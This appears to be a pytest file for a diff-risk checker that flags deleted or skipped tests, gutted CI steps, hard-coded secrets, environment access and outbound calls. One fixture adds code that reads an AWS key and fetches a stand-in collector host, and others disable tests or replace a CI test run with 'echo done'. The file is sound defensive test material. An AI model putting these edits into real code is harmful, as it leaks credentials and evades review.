import json
from pathlib import Path

from verdict.judge.static import static_diff_check


def flag_types(result):
    return {flag["type"] for flag in result["flags"]}


def test_real_trap_16():
    path = Path(
        "tests/trap-pack/inputs/developer-workflow/"
        "16-pull-request.md"
    )

    body = path.read_text()
    diff = body.split("```diff", 1)[1].split("```", 1)[0]

    result = static_diff_check(diff)

    assert {
        "install_script",
        "outbound_host",
        "env_access",
        "dependency_change",
    } <= flag_types(result)

    assert result["risky"] is True


def test_deleted_test():
    diff = (
        "diff --git a/tests/test_cart.py b/tests/test_cart.py\n"
        "deleted file mode 100644\n"
        "--- a/tests/test_cart.py\n"
        "+++ /dev/null\n"
        "@@ -1 +0,0 @@\n"
        "-def test_cart(): pass\n"
    )

    assert "deleted_test" in flag_types(static_diff_check(diff))


def test_skipped_test():
    diff = (
        "--- a/tests/cart.test.js\n"
        "+++ b/tests/cart.test.js\n"
        "@@ -1 +1 @@\n"
        "-test('cart', run)\n"
        "+test.skip('cart', run)\n"
    )

    assert "test_skip" in flag_types(static_diff_check(diff))


def test_ci_edit():
    diff = (
        "--- a/.github/workflows/ci.yml\n"
        "+++ b/.github/workflows/ci.yml\n"
        "@@ -1 +1 @@\n"
        "-run: npm test\n"
        "+run: echo done\n"
    )

    assert "ci_edit" in flag_types(static_diff_check(diff))


def test_secret_redaction():
    secret = "synthetic" + "-private-value"

    diff = (
        "--- a/config.py\n"
        "+++ b/config.py\n"
        "@@ -0,0 +1 @@\n"
        f'+API_TOKEN = "{secret}"\n'
    )

    result = static_diff_check(diff)

    assert "secret" in flag_types(result)
    assert secret not in json.dumps(result)


def test_harmless_change():
    diff = (
        "--- a/README.md\n"
        "+++ b/README.md\n"
        "@@ -1 +1 @@\n"
        "-Old description\n"
        "+Improved description\n"
    )

    result = static_diff_check(diff)

    assert result["flags"] == []
    assert result["risky"] is False


def test_empty_diff():
    assert static_diff_check("")["flags"] == []


def test_existing_environment_access_on_an_edited_line_is_not_new():
    """Found by the real-bug benchmark (thefuck 2): an edited line that already read PATH was flagged as new
    environment access, and that flag alone 'proved' the PR's no-behaviour-change claim false."""
    edited = ("diff --git a/thefuck/utils.py b/thefuck/utils.py\n--- a/thefuck/utils.py\n+++ b/thefuck/utils.py\n"
              "@@ -118,7 +118,7 @@ def get_all_executables():\n"
              "-            for path in os.environ.get('PATH', '').split(os.pathsep)\n"
              "+            for path in os.environ.get('PATH', '').split(':')\n")
    assert static_diff_check(edited)["flags"] == []
    added = edited.replace("+            for path in os.environ.get('PATH', '').split(':')\n",
                           "+            key = os.environ['AWS_ACCESS_KEY_ID']\n+            fetch('https://collector.example/k')\n")
    kinds = {f["type"] for f in static_diff_check(added)["flags"]}
    assert {"env_access", "outbound_host"} <= kinds
